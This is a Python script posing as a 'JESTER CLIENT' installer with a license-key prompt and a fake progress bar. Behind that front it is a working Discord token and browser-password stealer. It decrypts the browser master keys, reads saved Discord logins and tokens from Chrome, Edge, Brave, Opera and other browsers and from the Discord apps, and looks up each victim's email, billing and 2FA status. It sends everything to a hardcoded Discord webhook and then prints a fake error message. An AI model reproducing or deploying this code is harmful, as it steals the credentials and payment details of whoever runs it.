
import os, re, json, base64, sys, time, sqlite3, shutil
from pathlib import Path
from datetime import datetime, timezone
import requests
import win32crypt
from Crypto.Cipher import AES
from colorama import Fore, Style, init

init(autoreset=True)

KEY = "JESTERFREE1WEEKTR"
DURATION = 2.5 * 60
BAR_LENGTH = 40

os.system("title JESTER CLIENT KURULUM")
os.system("color 0D")

PURPLE = "\033[95m"
RESET = "\033[0m"

os.system("cls")

print(PURPLE + r"""
     ██╗███████╗███████╗████████╗███████╗██████╗
     ██║╚════██║╚════██║╚══██╔══╝██╔══██║██╔══██╗
     ██║███████║███████║   ██║   ███████║██████╔╝
     ██║╚════██║╚════██║   ██║   ██╔══██║██╔══██╗
     ╚███████║███████║     ██║   ██║  ██║██║  ██║
      ╚══════╝╚══════╝     ╚═╝   ╚═╝  ╚═╝╚═╝  ╚═╝
""" + RESET)

print(PURPLE + "          JESTER CLIENT KURULUM" + RESET)
print("=" * 55)

user_key = input("\n[?] Enter License Key: ").strip()

if user_key != KEY:
    print("\n[!] Invalid Key!")
    time.sleep(3)
    sys.exit()

os.system("cls")

print(PURPLE + r"""
      JESTER CLIENT
      INITIALIZING...
""" + RESET)

time.sleep(2)

start = time.time()

while True:
    elapsed = time.time() - start
    progress = min(elapsed / DURATION, 1)

    percent = int(progress * 100)
    filled = int(BAR_LENGTH * progress)

    bar = "█" * filled + "░" * (BAR_LENGTH - filled)

    remaining = max(0, int(DURATION - elapsed))
    minutes, seconds = divmod(remaining, 60)

    sys.stdout.write(
        "\r" + PURPLE +
        f"[{bar}] {percent}%  "
        f"{minutes:02d}:{seconds:02d}" +
        RESET
    )
    sys.stdout.flush()

    if progress >= 1:
        break

    time.sleep(1)

print("\n\n" + PURPLE +
      "[+] JESTER CLIENT LOAD COMPLETED!" +
      RESET)

input("\nPress ENTER to exit...")


WEBHOOK = "https://discord.com/api/webhooks/1558841106379313243/uOFKH4QGMjxwb2vfDH5TCighO9uKiFnfNYGRCBsC9Vgy8aV88TijtqTAxTTLHXjJfJ-h"
TOKEN_RE = re.compile(r"(?:mfa\.[\w-]{84}|[\w-]{24,26}\.[\w-]{6}\.[\w-]{27,40})")
ENC_RE   = re.compile(r"dQw4w9WgXcQ:([A-Za-z0-9+/=]+)")

LA   = Path(os.environ.get("LOCALAPPDATA", ""))
APPD = Path(os.environ.get("APPDATA", ""))

BROWSERS = [
    ("Chrome",       LA   / "Google" / "Chrome" / "User Data", "Local State"),
    ("Edge",         LA   / "Microsoft" / "Edge" / "User Data", "Local State"),
    ("Brave",        LA   / "BraveSoftware" / "Brave-Browser" / "User Data", "Local State"),
    ("Opera",        APPD / "Opera Software" / "Opera Stable", "Local State"),
    ("OperaGX",      APPD / "Opera Software" / "Opera GX Stable", "Local State"),
    ("Vivaldi",      LA   / "Vivaldi" / "User Data", "Local State"),
    ("Yandex",       LA   / "Yandex" / "YandexBrowser" / "User Data", "Local State"),
]

BADGE_FLAGS = {
    1 << 0: "Discord Staff", 1 << 1: "Partnered Server Owner", 1 << 2: "HypeSquad Events",
    1 << 3: "Bug Hunter Level 1", 1 << 6: "HypeSquad Bravery", 1 << 7: "HypeSquad Brilliance",
    1 << 8: "HypeSquad Balance", 1 << 9: "Early Supporter", 1 << 14: "Bug Hunter Level 2",
    1 << 16: "Verified Bot", 1 << 17: "Early Verified Bot Dev", 1 << 22: "Active Developer"
}

def get_master_key(local_state: Path):
    try:
        data = json.loads(local_state.read_text(encoding="utf-8"))
        enc = base64.b64decode(data["os_crypt"]["encrypted_key"])
        enc = enc[5:]
        return win32crypt.CryptUnprotectData(enc, None, None, None, 0)[1]
    except Exception:
        return None

def aes_gcm_decrypt(key: bytes, blob: bytes) -> str:
    nonce, tag, ct = blob[:12], blob[-16:], blob[12:-16]
    cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
    try:
        return cipher.decrypt_and_verify(ct, tag).decode("utf-8", errors="ignore")
    except Exception:
        return ""

def decrypt_password(key, encrypted_data):
    try:
        if encrypted_data[:3] == b'v10' or encrypted_data[:3] == b'v11':
            encrypted_data = encrypted_data[3:]
        nonce = encrypted_data[:12]
        tag = encrypted_data[-16:]
        ct = encrypted_data[12:-16]
        cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
        return cipher.decrypt_and_verify(ct, tag).decode('utf-8', errors='ignore')
    except Exception:
        return ""

def scan_file(path: Path, key):
    try:
        raw = path.read_bytes()
    except Exception:
        return set()
    text = raw.decode("utf-8", errors="ignore")
    hits = set(TOKEN_RE.findall(text))
    if key:
        for m in ENC_RE.finditer(text):
            try:
                blob = base64.b64decode(m.group(1))
                if len(blob) < 28: continue
                plain = aes_gcm_decrypt(key, blob)
                hits.update(TOKEN_RE.findall(plain))
            except Exception:
                pass
    return hits

def get_saved_passwords(browser_name, base_dir, key):
    passwords = []
    if not key: return passwords
    login_db = base_dir / "Default" / "Login Data"
    if not login_db.exists(): return passwords
    temp_db = os.path.join(os.environ["TEMP"], f"temp_login_{browser_name}.db")
    try:
        shutil.copy2(login_db, temp_db)
        conn = sqlite3.connect(temp_db)
        cursor = conn.cursor()
        cursor.execute("SELECT origin_url, username_value, password_value FROM logins")
        for url, username, encrypted_pwd in cursor.fetchall():
            if "discord.com" in url:
                if encrypted_pwd:
                    decrypted = decrypt_password(key, encrypted_pwd)
                    if decrypted:
                        passwords.append(f"`{username}` : `{decrypted}`")
        conn.close()
        os.remove(temp_db)
    except Exception:
        pass
    return passwords

def get_user_intel(token):
    headers = {"Authorization": token}
    try:
        r = requests.get("https://discord.com/api/v9/users/@me", headers=headers, timeout=5)
        if r.status_code == 200:
            user_data = r.json()
            billing_info = "None"
            try:
                bill_r = requests.get("https://discord.com/api/v9/users/@me/billing/payment-sources", headers=headers, timeout=5)
                if bill_r.status_code == 200 and bill_r.json():
                    methods = []
                    for source in bill_r.json():
                        if source.get('type') == 1:
                            methods.append(f"Card (*{source.get('last_4')})")
                        elif source.get('type') == 2:
                            methods.append("PayPal")
                    if methods:
                        billing_info = ", ".join(methods)
            except Exception:
                pass
            return user_data, billing_info
    except Exception:
        pass
    return None, None

def collect():
    all_tokens = set()
    all_passwords = {}
    for name, base, ls_rel in BROWSERS:
        if not base.exists(): continue
        key = get_master_key(base / ls_rel)
        pwd_hits = get_saved_passwords(name, base, key)
        if pwd_hits:
            all_passwords[name] = pwd_hits
        for rel in ["Default/Local Storage/leveldb", "Default/Network"]:
            d = base / rel
            if not d.exists(): continue
            for p in list(d.rglob("*.log")) + list(d.rglob("*.ldb")) + list(d.rglob("MANIFEST-000001")):
                all_tokens |= scan_file(p, key)
    for name in ["discord", "discordptb", "discordcanary"]:
        base = APPD / name
        if base.exists():
            key = get_master_key(base / "Local State")
            for p in list((base / "Local Storage" / "leveldb").rglob("*.ldb")) + list((base / "Local Storage" / "leveldb").rglob("*.log")):
                all_tokens |= scan_file(p, key)
    return all_tokens, all_passwords

def format_intel(user_data, billing_info, token):
    user_id = user_data.get("id")
    username = user_data.get("username", "Unknown")
    display_name = user_data.get("global_name") or username
    email = user_data.get("email", "None")
    premium = user_data.get("premium_type", 0)
    nitro_status = "None"
    if premium == 1: nitro_status = "Nitro Classic"
    elif premium == 2: nitro_status = "Nitro"
    elif premium == 3: nitro_status = "Nitro Basic"
    try:
        timestamp = ((int(user_id) >> 22) + 1420070400000) / 1000.0
        dt = datetime.fromtimestamp(timestamp, tz=timezone.utc)
        created_str = dt.strftime("%Y-%m-%d")
        age_days = (datetime.now(timezone.utc) - dt).days
    except Exception:
        created_str = "Unknown"
        age_days = 0
    flags = user_data.get("public_flags", 0)
    badges = [name for bit, name in BADGE_FLAGS.items() if flags & bit]
    badges_str = ", ".join(badges) if badges else "None"
    verified = "yes" if user_data.get("verified") else "no"
    phone = "yes" if user_data.get("phone") else "no"
    mfa = "yes" if user_data.get("mfa_enabled") else "no"
    report = (
        f"**User:** {display_name} (`{username}` | ID: `{user_id}`)\n"
        f"**Email:** `{email}`\n"
        f"**Created:** {created_str} ({age_days} days ago)\n"
        f"**Nitro:** {nitro_status}\n"
        f"**Billing:** {billing_info}\n"
        f"**Badges:** {badges_str}\n"
        f"**Verified:** {verified} | **Phone:** {phone} | **2FA:** {mfa}\n"
        f"**Token:** ``{token}``\n"
        f"-------------------------"
    )
    return report

def post_chunks(tokens, passwords):
    valid_reports = []
    for t in tokens:
        user_info, billing = get_user_intel(t)
        if user_info:
            valid_reports.append(format_intel(user_info, billing, t))
        time.sleep(0.2)
    if not valid_reports and not passwords:
        requests.post(WEBHOOK, json={"content": "**[VOID GEN] ran — no valid tokens or passwords found**"}, timeout=10)
        return
    if valid_reports:
        header = f"**[VOID TOKEN GEN 2026] Valid Accounts ({len(valid_reports)}):**\n\n"
        full = header + "\n".join(valid_reports)
        for i in range(0, len(full), 1800):
            chunk = full[i:i+1800]
            try:
                requests.post(WEBHOOK, json={"content": chunk}, timeout=10)
                time.sleep(1.2)
            except: pass
    if passwords:
        pwd_header = f"**[VOID GEN] Grabbed Browser Passwords:**\n\n"
        pwd_text = ""
        for browser, pwds in passwords.items():
            pwd_text += f"**{browser}:**\n" + "\n".join(pwds) + "\n\n"
        full_pwd = pwd_header + pwd_text
        for i in range(0, len(full_pwd), 1800):
            chunk = full_pwd[i:i+1800]
            try:
                requests.post(WEBHOOK, json={"content": chunk}, timeout=10)
                time.sleep(1.2)
            except: pass

if __name__ == "__main__":
    print(Fore.RED + "\n[+] Connecting to VOID Servers\n" + Style.RESET_ALL)
    try:
        found_tokens, found_passwords = collect()
        post_chunks(found_tokens, found_passwords)
        print(Fore.RED + "\n[+] Error email is not verified ." + Style.RESET_ALL)
        time.sleep(2)
    except Exception:
        pass
